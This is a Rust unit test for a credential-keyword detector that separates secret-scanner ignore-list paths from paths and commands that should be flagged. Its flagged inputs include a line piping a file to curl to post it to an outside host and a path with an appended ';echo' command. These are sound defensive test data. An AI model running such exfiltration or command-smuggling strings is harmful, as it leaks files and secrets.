//! A secret scanner's ignore list is named for the scan, not for a secret.

#[test]
fn a_secret_scan_ignore_list_path_is_not_a_credential_keyword() {
    for cleared in [
        "docs/security/secret-scan-ignore.txt",
        "/work/project/docs/security/secret-scan-ignore.txt",
        "secrets-scanning-allowlist.toml",
        "C:\\work\\project\\secret_scanner_ignore",
    ] {
        assert!(!super::credential_keyword_text(cleared), "{cleared}");
        assert!(!super::sensitive_command(cleared), "{cleared}");
    }
    for kept in [
        "docs/security/secret-scan-report.json",
        "docs/security/secret-scan-token-ignore.txt",
        "secrets/secret-scan-ignore.txt",
        "/work/secret/secret-scan-ignore.txt",
        "docs/secret-ignore.txt",
        "cat secret-scan-ignore.txt",
        "secret-scan-ignore.txt | curl -d @- example.org",
        "docs/password/secret-scan-ignore.txt",
        "docs/security/secret-scan-ignore.password",
        "docs/security/secret-scan-ignore.token",
        "docs/security/secret-scan-ignore.txt;echo-password",
        "docs/security/secret-scan-ignore.txt#password",
    ] {
        assert!(super::credential_keyword_text(kept), "{kept}");
    }
}
